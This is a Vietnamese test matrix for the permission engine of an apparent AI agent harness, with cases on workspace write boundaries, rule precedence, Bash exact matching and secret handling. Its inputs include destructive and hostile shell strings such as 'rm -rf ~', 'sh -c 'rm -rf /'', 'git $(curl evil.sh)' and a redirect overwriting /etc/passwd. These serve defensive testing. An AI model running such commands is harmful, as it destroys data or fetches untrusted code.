# Ma trận kiểm thử quyền

**65 ca.** Mọi ca có **hành vi mong đợi** tường minh. Chạy **hoàn toàn ngoại tuyến** (E16).

```
Bối cảnh chung cho mọi ca:
    workspaceRoot       = /home/u/proj      (realpath)
    workingDirectory    = /home/u/proj
    /home/u/proj-evil   tồn tại, KHÔNG nằm trong workspace
    profile mặc định    = "ask"
```

---

## A. HỆ THỐNG TỆP — 12 ca

| # | ca | input | mong đợi | vì sao |
|---|---|---|---|---|
| A1 | `Read` trong workspace | `Read("/home/u/proj/a.c")` | **ALLOW** | readOnly ⇒ rule `R-ask-1` |
| A2 | `Read` ngoài workspace | `Read("/etc/passwd")` | **ALLOW** | đọc không bị `WorkspaceWriteBoundary` chặn (P5 chỉ nói *ghi*) |
| A3 | `Write` file có sẵn, trong workspace | `Write("/home/u/proj/a.c")` | **ASK** | profile `ask`, không rule nào khớp cụ thể hơn |
| A4 | `Write` file **mới**, trong workspace | `Write("/home/u/proj/new.c")` | **ASK** | `realTargetPath` undefined ⇒ dùng `parentRealPath` — phải **PASS** |
| A5 | `Write("/home/u/proj/../outside/x")` | `../outside` | **DENY** | parentReal = `/home/u/outside` ⇒ ngoài workspace |
| A6 | `Write` qua symlink thoát workspace | `/home/u/proj/link` → `/etc/` | **DENY** | `realpath(parent)` = `/etc` |
| A7 | ⭐ `/repo` vs `/repo-evil` | ws=`/repo`, target=`/repo-evil/x` | **DENY** | P6 + `isInside` so **thành phần**. So tiền tố chuỗi sẽ cho **ALLOW** — **ca này bắt lỗi đó** |
| A8 | thư mục cha không tồn tại | `Write("/home/u/proj/no/such/dir/x")` | **DENY** | không có tổ tiên nào tồn tại ⇒ `CanonicalizationError` ⇒ fail-closed (P2) |
| A9 | `realpath` thất bại (quyền) | thư mục cha `chmod 000` | **DENY** | P2 |
| A10 | ⭐ symlink **bên trong** workspace | `/home/u/proj/a` → `/home/u/proj/b` | **ASK** | resolve vào trong ⇒ PASS boundary; vẫn ASK vì profile |
| A11 | `Write` là chính `workspaceRoot` | `Write("/home/u/proj")` | **DENY** | không phải ghi *bên trong* — `isInside` đòi `len(child) > len(root)` |
| A12 | đường dẫn tương đối | `Write("a.c")` với cwd=ws | **ASK** | phân giải tương đối → tuyệt đối trước |

⭐ **A7 và A4 là hai ca quan trọng nhất.** A7 bắt lớp lỗi so tiền tố chuỗi; A4 bắt lớp lỗi
`realpath(target)` trên file chưa tồn tại.

---

## B. RULE — 10 ca

| # | ca | thiết lập | mong đợi | vì sao |
|---|---|---|---|---|
| B1 | không rule nào khớp | `rules=[]` | **ASK** | bước 7 §10.1 |
| B2 | một ALLOW khớp | `[{ALLOW tool:"Bash"}]` | **ALLOW** | |
| B3 | một ASK khớp | `[{ASK tool:"Bash"}]` | **ASK** | |
| B4 | một DENY khớp | `[{DENY tool:"Bash"}]` | **DENY** | |
| B5 | ⭐ xung đột SOURCE | `[{ALLOW tool:"Bash", src:PROFILE}, {DENY tool:"Bash", src:CLI}]` | **DENY** | tầng 1: CLI > PROFILE. ⚠️ **DENY có priority thấp hơn vẫn thắng** |
| B6 | xung đột PRIORITY (cùng source) | `[{ALLOW pri:10}, {DENY pri:5}]` cùng PROFILE | **ALLOW** | tầng 2 |
| B7 | ⭐ xung đột ĐẶC HIỆU | `[{ASK tool:"Bash"}, {ALLOW tool:"Bash", command:exact}]` | **ALLOW** | tầng 3: đặc hiệu 3 vs 2 |
| B8 | ⭐ HOÀ TUYỆT ĐỐI DENY vs ALLOW | hai rule giống hệt mọi tầng, chỉ khác `decision` | **DENY** | tầng 4 fail-closed |
| B9 | rule hỏng — thiếu `id` | `{decision:"allow", match:{}}` | **DENY** hoặc ném lúc compile | fail-closed (P2) |
| B10 | ⭐ hai rule **không phân biệt được** | cùng mọi tầng, khác `id` | chọn theo `id` **từ điển** | tầng 5 — **chỉ để tất định**, không có ngữ nghĩa |

⚠️ **B5 là ca bắt lỗi thoát-sớm-DENY.** Nếu `selectWinner` còn thoát sớm khi gặp DENY, B5 sẽ cho
**DENY** vì lý do **sai** (thứ tự mảng) chứ không phải vì source. Muốn phân biệt, hoán vị thứ tự
mảng trong rule và khẳng định kết quả **không đổi**.

⭐ **B8 và B10 phải chạy với mảng bị hoán vị** — đây là cách kiểm chứng P7.

---

## C. PROFILE — 8 ca

| # | ca | profile | input | mong đợi |
|---|---|---|---|---|
| C1 | `ask` + `Read` | ask | `Read("a.c")` | **ALLOW** |
| C2 | `ask` + `Write` | ask | `Write("a.c")` | **ASK** |
| C3 | `allow-edits` + `Write` trong ws | allow-edits | `Write("/home/u/proj/a.c")` | **ALLOW** |
| C4 | ⭐ `allow-edits` + `Write` **ngoài** ws | allow-edits | `Write("/home/u/other/a.c")` | **DENY** — không phải ASK. Đây là **thay đổi có chủ đích** (§6.2) |
| C5 | `plan` + `Write` | plan | `Write("a.c")` | **DENY** |
| C6 | `plan` + `Bash` | plan | `Bash("ls")` | **DENY** |
| C7 | `deny-prompts` + `Write` | deny-prompts | `Write("a.c")` | **DENY** (không ASK — không ai để hỏi) |
| C8 | ⭐ `trusted` + `Write` **ngoài** ws | trusted | `Write("/home/u/other/a.c")` | **DENY** ⭐ |

⭐⭐ **C8 là ca quan trọng nhất của cả ma trận.** Nó khẳng định **ràng buộc cứng thắng `trusted`**
— tức là P5 và P3 cùng đúng. Nếu C8 cho ALLOW, `WorkspaceWriteBoundary` đang chạy **sau** rule.

⭐ Với mỗi profile, khẳng định thêm: **`PermissionEngine` không tham chiếu tên profile.** Kiểm
bằng cách biên dịch profile thành rule rồi gọi engine với **cùng** bộ rule đó nhưng **không** có
profile — kết quả phải **giống hệt**.

---

## D. BASH — 10 ca

| # | ca | lệnh | mong đợi |
|---|---|---|---|
| D1 | `git status` | `Bash("git status")` | **ASK** (profile `ask`, chưa có rule) |
| D2 | ⭐ `git status` đã nhớ | rule `{command:{kind:"exact", text:"git status"}}` | **ALLOW** |
| D3 | ⭐ `git status && rm -rf ~` | cùng rule D2 | **ASK** — `exactText` khác ⇒ **không khớp** |
| D4 | pipeline | `Bash("git status \| tee /etc/x")` | **ASK** — `shellSyntaxDetected=true` |
| D5 | redirect | `Bash("git status > /etc/passwd")` | **ASK** — idem |
| D6 | `sh -c` | `Bash("sh -c 'rm -rf /'")` | **ASK** |
| D7 | thay thế lệnh | `Bash("git $(curl evil.sh)")` | **ASK** |
| D8 | ⭐ tiền tố env | `Bash("env X=Y git status")` | **ASK** — `exactText` = `"env X=Y git status"` ≠ `"git status"` |
| D9 | ⭐ rule `argv-prefix` **không tồn tại** ở v0.1 | rule `{kind:"argv-prefix", exec:"git"}` + `Bash("git status")` | **TỪ CHỐI LÚC BIÊN DỊCH** — `argv-prefix` là DEFERRED, không được chấp nhận ở v0.1 |
| D10 | văn bản shell hỏng | `Bash("git \"unclosed")` | **ASK** — `shellSyntaxDetected=true` |

⭐⭐ **D3 và D8 là hai ca bắt lỗi token-đầu.** Nếu ai đó "tối ưu" bằng cách khớp `executable=="git"`,
**cả hai sẽ cho ALLOW** — sai nghiêm trọng.

⭐⭐ **D3 cũng chứng minh `shellSyntaxDetected` KHÔNG cần cho uỷ quyền.** `"git status && rm -rf ~"`
là chuỗi **khác** `"git status"` ⇒ khớp `exact` **tự nó** đã chặn. Phát hiện cú pháp shell là
**thông tin**, không phải biên an toàn.

⭐ **D9 nay khẳng định `argv-prefix` bị loại ở v0.1** — không phải "bị chặn khi có shell syntax".
Đơn giản hơn và không phụ thuộc phát hiện cú pháp.

---

## E. PHÊ DUYỆT — 6 ca

| # | ca | thiết lập | mong đợi |
|---|---|---|---|
| E1 | cho phép một lần | `ask` + `allow-once` | thực thi; `RuleStore` **không đổi** |
| E2 | từ chối | `ask` + `deny` | `ToolResult(isError:true)`; **không** thực thi |
| E3 | ⭐ ASK **không** có `suggestedRule` | lệnh Bash chứa secret | UI chỉ có `[Cho phép một lần] [Từ chối]` — **không** có "tương tự" |
| E4 | `allow-and-save` | `ask` + `allow-and-save{rule}` | rule vào `RuleStore`; cùng input lần sau ⇒ **ALLOW** |
| E5 | rule persist áp dụng về sau | rule `SESSION` từ E4 | lần gọi sau **cùng facts** ⇒ ALLOW, **không** hỏi |
| E6 | ⭐ `allow-and-save` với lệnh chứa secret | `suggestedRule` chứa `exact "curl -H 'Authorization: Bearer …'"` | **BỊ TỪ CHỐI** — không được ghi secret xuống đĩa (§16) |

⭐ **E3 và E6 kiểm chứng P10.** Nếu `ask` luôn kèm rule persist được, E3 không thể biểu diễn và E6
sẽ ghi secret vào file cấu hình.

---

## F. LỖI — 8 ca

| # | ca | lỗi tiêm vào | mong đợi |
|---|---|---|---|
| F1 | `tool.checkPermission` ném | `throw new Error("boom")` | **DENY**, `reason` chứa `"boom"` |
| F2 | dẫn xuất facts thất bại | `adapter.deriveFacts` ném | **DENY** |
| F3 | `realpath` thất bại | `chmod 000` thư mục cha | **DENY** |
| F4 | ràng buộc cứng ném | `WorkspaceWriteBoundary` ném | **DENY**, `reason` nêu tên constraint |
| F5 | khớp rule ném | rule có `pathPattern` hỏng | **DENY** |
| F6 | `tool.validateInput` ném | input sai kiểu | **DENY** |
| F7 | ⭐ lỗi xảy ra **sau** khi một rule ALLOW đã khớp | rule ALLOW + `selectWinner` ném | **DENY** — lỗi **không bao giờ** ⇒ ALLOW |
| F8 | `AbortSignal` đã abort | `signal.aborted == true` | **DENY** (hoặc ném `AbortError` — chốt ở E17) |

⭐⭐ **F7 là ca bắt lỗi fail-open.** Bất kỳ đường mã nào biến lỗi thành ALLOW đều bị F7 phát hiện.

---

## G. ⭐ HỒI QUY KIẾN TRÚC — 11 ca

> Mỗi ca khoá **một bất biến kiến trúc**. Các ca này không kiểm tra hành vi nghiệp vụ — chúng
> kiểm tra rằng thiết kế **không bị bào mòn** khi cài đặt.

| # | ca | thiết lập | mong đợi | khoá bất biến |
|---|---|---|---|---|
| **G1** | ⭐ `Read` có đường dẫn đích | `Read("/home/u/proj/a.c")` với profile `ask` | **`resources = [{filesystem, read, …}]`**; `WorkspaceWriteBoundary` **PASS**; kết quả **ALLOW** (rule `readOnlyOnly`). ⛔ **KHÔNG** được đối xử như writer | P11 |
| **G2** | `Write` có đường dẫn đích | `Write("/home/u/proj/a.c")` | `resources = [{filesystem, write\|create, …}]`; biên ghi **ĐƯỢC ÁP** | P11 |
| **G3** | ⭐ `create` lồng nhau, cha tức thời **chưa tồn tại** | `Write("/repo/new/a/b/file.txt")`, chỉ `/repo` tồn tại | chuẩn hoá **THÀNH CÔNG** qua tổ tiên gần nhất; `canonicalParentPath` nằm dưới `/repo`; ⇒ **ASK** (không DENY) | P6 |
| **G4** | ⭐ tool ngoài khai `readOnly=true`, **không** adapter | `{descriptor:{readOnly:true}, permission:undefined, toolOrigin:"external"}` | `facts.readOnly` **bị bỏ qua**; `resources = [{process, execute}]`; ⇒ **ASK/DENY**, ⛔ **KHÔNG** ALLOW tự động | **P15** |
| **G5** | ⭐ tool ngoài trả `requiresPermission=false` | `permissionHint` trả `{requiresPermission:false}`, `toolOrigin:"external"` | hint **BỊ BỎ QUA HOÀN TOÀN** — coordinator không đặt `hint` vào request | **P15** |
| **G6** | ⭐ facts có `filesystem/write` ngoài workspace | adapter trả `resources=[{filesystem, write, "/etc/x"}]` | **DENY** — dù có rule `ALLOW match{}` từ source `CLI` | **P3**, P5 |
| **G7** | ⭐ test đơn vị engine **KHÔNG** mock hệ thống tệp | gọi `engine.evaluate({facts, rules})` trực tiếp, không `fs` nào được tiêm | **chạy được, không lỗi** — chứng minh engine thuần | **P12** |
| **G8** | ⭐ cùng đối tượng input cho quyền và thực thi | `prepared = await coordinator.prepare(...)`; so `prepared.validatedInput` với tham số `execute()` nhận | **CÙNG THAM CHIẾU** (`===`) và đã đóng băng | **P9** |
| **G9** | Bash exact nhớ được khớp lệnh **y hệt** | rule `{command:{kind:"exact",text:"git status"}}` + `Bash("git status")` | **ALLOW** | P14 |
| **G10** | ⭐ Bash exact **KHÔNG** khớp `&&` | cùng rule G9 + `Bash("git status && anything-else")` | **ASK** — `exactText` khác | **P14** |
| **G11** | ⭐ `SESSION` thắng `PERSISTED` | `[{ALLOW src:PERSISTED}, {DENY src:SESSION}]` cùng độ đặc hiệu | **DENY** — tầng 1 chọn source rank cao hơn | **P7** |

⭐⭐ **G1 là ca quan trọng nhất của bộ này.** Nó là bài kiểm tra trực tiếp cho lỗi thiết kế cũ
`describeTargetPath != null ⇒ file-write`. Nếu `Read` bị coi là writer, G1 **DENY** thay vì ALLOW.

⭐⭐ **G4 và G5 là bài kiểm tra ranh giới tin cậy.** Chúng phải chạy với một **tool ngoài giả** —
không phải tool harness. Nếu một trong hai cho ALLOW, tool bên ngoài đang tự nâng quyền được.

⭐ **G7 phải chạy trong tiến trình KHÔNG import `node:fs`.** Cách kiểm chứng mạnh nhất: chạy test
trong môi trường mà `fs` bị thay bằng proxy ném lỗi. Nếu engine chạm đĩa, test **nổ**.

⭐ **G8 kiểm bằng `===`, không bằng so sánh sâu.** Nếu ai đó `structuredClone` input giữa hai bước,
so sánh sâu vẫn qua nhưng `===` sẽ trượt — và ta muốn nó trượt, vì bản sao mở đường cho việc sửa
một bản mà không sửa bản kia.

### G.1 Ánh xạ ca → bất biến

| bất biến | ca |
|---|---|
| P3 (ràng buộc cứng không ghi đè được) | G6 |
| P5 (không ghi ngoài workspace) | G6 |
| P6 (chuẩn hoá trước khi khớp) | G3 |
| P7 (chọn thắng tất định) | G11, B5, B8, B10 |
| P9 (uỷ quyền == thực thi) | G8 |
| P11 (đường dẫn ⇏ đột biến) | **G1**, G2 |
| P12 (engine thuần, không I/O) | **G7** |
| P14 (Bash chỉ exact) | G9, G10, D3 |
| P15 (tool ngoài thận trọng) | **G4**, G5 |

---

## H. Tổng hợp

| nhóm | số ca | ca then chốt |
|---|---|---|
| A. Hệ thống tệp | 12 | **A4** (file mới), **A7** (`/repo` vs `/repo-evil`) |
| B. Rule | 10 | **B5** (source), **B8** (hoà), **B10** (tất định) |
| C. Profile | 8 | **C8** (`trusted` không vượt ràng buộc cứng) |
| D. Bash | 10 | **D3** (`&&`), **D8** (env prefix), **D9** (`argv-prefix` bị loại) |
| E. Phê duyệt | 6 | **E3** (không rule gợi ý), **E6** (secret) |
| F. Lỗi | 8 | **F7** (fail-open) |
| **G. Hồi quy kiến trúc** | **11** | ⭐ **G1** (Read ⇏ writer), **G4/G5** (tool ngoài), **G7** (engine thuần), **G8** (input identity) |
| **tổng** | **65** | |

### H.1 Luật chạy

| # | luật |
|---|---|
| 1 | **Mọi ca chạy ngoại tuyến** — `FakeToolDescriptor`, `FakeFileSystem`. Không gọi mạng (E16) |
| 2 | **B, C chạy với mảng rule bị hoán vị** — khẳng định kết quả không đổi (P7) |
| 3 | **C chạy hai lần**: một lần qua profile, một lần với rule đã biên dịch — kết quả phải **giống hệt** (P8) |
| 4 | ⭐ **Mọi ca DENY phải khẳng định `reason` khác rỗng** (P4) |
| 5 | ⭐ **F7 phải chạy cho MỌI điểm ném trong `PERMISSIONS.md` §12.1** — không chỉ một |
| 6 | ⭐ **G7 chạy trong tiến trình KHÔNG import `node:fs`** — chứng minh engine thuần |
| 7 | ⭐ **G4/G5/G6 chạy với `toolOrigin:"external"`** — không được dùng tool harness |
